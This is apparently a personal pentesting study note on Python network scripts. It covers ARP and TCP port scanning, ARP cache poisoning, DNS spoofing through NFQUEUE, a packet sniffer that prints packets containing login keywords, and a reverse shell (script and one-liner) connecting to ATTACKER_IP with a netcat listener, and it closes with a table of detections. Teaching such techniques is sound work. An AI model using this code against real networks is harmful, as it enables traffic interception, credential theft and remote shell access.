---
title: "Python Network Scripts"
created: 2026-11-17
updated: 2026-12-25
type: technique
tags: [python, network, scripting, technique]
---

Python patterns for network discovery, scanning, and manipulation at Layer 2–4.

## ARP Scanning with `scapy`

ARP scanning discovers live hosts on the local subnet. A host has to answer ARP requests to communicate over IPv4 on the segment, even if its firewall drops ICMP, so an ARP scan is more reliable than a ping sweep:

```python
from scapy.all import *

def arp_scan(network, iface="eth0"):
    request = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=network)
    answered, _ = srp(request, iface=iface, timeout=2, retry=1, verbose=False)
    return {reply.psrc: reply.hwsrc for _, reply in answered}

for ip, mac in arp_scan("192.0.2.0/24").items():
    print(ip, mac)
```

- `Ether(dst="ff:ff:ff:ff:ff:ff")` sends the request to the broadcast address, because the MAC address of the target isn't known yet
- `ARP(pdst=...)` accepts a single address or a CIDR range
- `srp()` sends and receives at layer 2. `sr()` works at layer 3
- `retry=1` repeats the request once for hosts that didn't answer. Add `inter=0.1` to slow the scan down
- The script needs root for raw sockets
- ARP isn't routed, so the scan covers only the local network segment

## TCP Port Scanning with `socket`

This is a connect scan, like Nmap's `-sT`. The operating system performs the full TCP handshake for each port:

```python
import socket

def port_scan(ip, ports, timeout=0.5):
    open_ports = []
    for port in ports:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        if sock.connect_ex((ip, port)) == 0:  # 0 = success
            open_ports.append(port)
        sock.close()
    return open_ports
```

- `connect_ex()` returns an error number, while `connect()` raises an exception. A loop over many ports therefore needs no `try` block
- `AF_INET` selects IPv4 (`AF_INET6` for IPv6), and `SOCK_STREAM` selects TCP
- Resolve a host name once with `socket.gethostbyname()` before the loop, to avoid a DNS lookup for every port

### Reading the Return Code

| Code on Linux | `errno` name | Meaning |
|---|---|---|
| `0` | none | Handshake completed: **open** |
| `111` | `ECONNREFUSED` | RST came back: **closed** |
| `11` | `EAGAIN` | Nothing came back before the timeout: **filtered**, or the timeout is too short |

![Open port: the handshake completes and connect_ex returns 0.](../Attachments/figures/connect-ex-open.svg)

![Closed port: a RST comes back and connect_ex returns 111 at once.](../Attachments/figures/connect-ex-closed.svg)

![Filtered port: nothing comes back and connect_ex returns 11 after the timeout.](../Attachments/figures/connect-ex-silent.svg)

Return the code together with the port. A list of open ports alone hides the difference between a closed and a firewalled one.

### Scanning with Threads

A closed port answers at once, a filtered one blocks the loop for the whole timeout. The waiting needs no CPU, so threads help in spite of Python's global interpreter lock:

```python
import socket
from concurrent.futures import ThreadPoolExecutor

def probe(ip, port, timeout=0.5):
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.settimeout(timeout)
        return port, s.connect_ex((ip, port))

def port_scan(ip, ports, workers=50):
    with ThreadPoolExecutor(max_workers=workers) as pool:
        results = pool.map(lambda p: probe(ip, p), ports)
        return [port for port, code in results if code == 0]
```

![100 silent ports take 50.1 seconds with one worker and 1.0 second with 50 workers](../Attachments/figures/threaded-port-scan-timing.svg)

- More workers mean more packets at once, and a slow or rate-limited target then looks silent. If a second run finds other ports, lower `workers` or raise the timeout
- Every worker holds a socket, so the limit of open files (`ulimit -n`) caps the number
- It is a full connect scan. The target service sees and may log each connection. For real work use [[Nmap Basic Port Scans]], a script like this one is for hosts where you can't install Nmap

### Common Service Ports

| Port | Service | Port | Service |
|------|---------|------|---------|
| 21 | FTP | 443 | HTTPS |
| 22 | SSH | 445 | SMB |
| 23 | Telnet | 3306 | MySQL |
| 25 | SMTP | 3389 | RDP |
| 53 | DNS | 5432 | PostgreSQL |
| 80 | HTTP | 8080 | HTTP Proxy |

## ARP Spoofing with `scapy`

Man-in-the-middle through ARP cache poisoning. The victim is told that the gateway has your MAC address, and the gateway is told the same about the victim:

```python
from scapy.all import *

def spoof(target_ip, spoof_ip):
    # Send ARP reply: "spoof_ip is at MY mac"
    target_mac = getmacbyip(target_ip)
    packet = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    sendp(packet, verbose=False)

def restore(target_ip, gateway_ip):
    target_mac = getmacbyip(target_ip)
    gateway_mac = getmacbyip(gateway_ip)
    packet = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac,
                                         psrc=gateway_ip, hwsrc=gateway_mac)
    sendp(packet, count=4, verbose=False)
```

Run `spoof()` for both directions in a loop every second or two, because victims refresh their cache and Linux skips an update that comes within a second of the last one, and call `restore()` for both when you stop. Build the Ethernet layer yourself and use `sendp()`: with `send()`, current Scapy warns that the destination MAC is missing.

Enable IP forwarding: `echo 1 > /proc/sys/net/ipv4/ip_forward`

> See full implementation: [ARP_Spoofer](https://github.com/TroJan2001/Security-and-Ethical-Hacking/tree/main/ARP_Spoofer)

## DNS Spoofing with `scapy` + `netfilterqueue`

Intercept DNS queries and return forged responses:

```python
from scapy.all import *
from netfilterqueue import NetfilterQueue

def process_packet(packet):
    pkt = IP(packet.get_payload())
    if pkt.haslayer(DNSRR):  # DNS response
        # Replace the answer with the attacker's IP
        pkt[DNS].an = DNSRR(rrname=pkt[DNSQR].qname, rdata="ATTACKER_IP")
        pkt[DNS].ns = pkt[DNS].ar = None
        pkt[DNS].ancount, pkt[DNS].nscount, pkt[DNS].arcount = 1, 0, 0
        del pkt[IP].len, pkt[IP].chksum
        del pkt[UDP].len, pkt[UDP].chksum
        packet.set_payload(bytes(pkt))
    packet.accept()

queue = NetfilterQueue()
queue.bind(0, process_packet)
queue.run()
```

The record counts must match what is in the packet, or the client drops it as malformed. This works only for plain DNS on port 53: DNS over HTTPS or TLS doesn't pass through here, and DNSSEC-validating clients reject the answer.

Requires iptables rule: `iptables -I FORWARD -j NFQUEUE --queue-num 0`

![The DNS answer waits in NFQUEUE while the script changes the address, then travels on to the victim](../Attachments/figures/nfqueue-dns-rewrite.svg)

> See full implementation: [DNS_Spoofer](https://github.com/TroJan2001/Security-and-Ethical-Hacking/tree/main/DNS_Spoofer)

## Packet Sniffing with `scapy`

Capture and filter live traffic:

```python
from scapy.all import *

def sniff_callback(packet):
    if packet.haslayer(IP) and packet.haslayer(Raw):
        load = packet[Raw].load.decode(errors="ignore")
        keywords = ["username", "password", "login", "pass"]
        if any(kw in load.lower() for kw in keywords):
            print(f"[+] {packet[IP].src} -> {packet[IP].dst}")
            print(f"    {load}")

sniff(iface="eth0", store=False, prn=sniff_callback)
```

- `store=False` = don't keep packets in memory (critical for long captures)
- Filter with BPF: `sniff(filter="tcp port 80")`. On Linux the filter runs in the kernel, so Python never sees the rest
- `packet.haslayer(DNS)` for protocol-specific filtering. HTTP needs its own import: `from scapy.layers.http import HTTPRequest`

![From the network card through the BPF filter in the kernel to the prn callback](../Attachments/figures/scapy-sniff-path.svg)

> See full implementation: [PacketSniffer](https://github.com/TroJan2001/Security-and-Ethical-Hacking/tree/main/PacketSniffer)

## Reverse Shell (Python)

A minimal TCP reverse shell that connects back to the attacker:

```python
import socket, subprocess, os

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("ATTACKER_IP", 4444))
os.dup2(s.fileno(), 0)  # stdin
os.dup2(s.fileno(), 1)  # stdout
os.dup2(s.fileno(), 2)  # stderr
subprocess.call(["/bin/sh", "-i"])
```

Catch with: `nc -lvnp 4444`

One-liner version:
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

## Defender's Perspective

| Attack | Detection |
|--------|-----------|
| ARP scanning | A burst of ARP requests from one host, visible to a NIDS or the switch (ARP rate limiting) |
| Port scanning | Firewall and flow logs: one source, many ports or hosts in a short time. An IPS can block it |
| ARP spoofing | Dynamic ARP Inspection (DAI) with DHCP snooping on managed switches, static ARP entries, alerts when one MAC claims several IPs |
| DNS spoofing | DNSSEC validation, monitoring for mismatched DNS responses |
| Packet sniffing | Encrypted protocols (HTTPS, SSH), network segmentation |

## Related Notes

- [[Python Recon Scripts]] — web enumeration, downloads
- [[Python Exploitation Scripts]] — hash cracking, brute-force, Impacket
- [[Python Pentest Libraries]] — full library reference

## References

- [Scapy documentation: usage](https://scapy.readthedocs.io/en/latest/usage.html)
- [Python documentation: socket](https://docs.python.org/3/library/socket.html)
- [NetfilterQueue: README](https://github.com/oremanj/python-netfilterqueue)
- Based on: TryHackMe, [*Python: Pentesting Scripts*](https://tryhackme.com/room/pythonpentestingscripts)
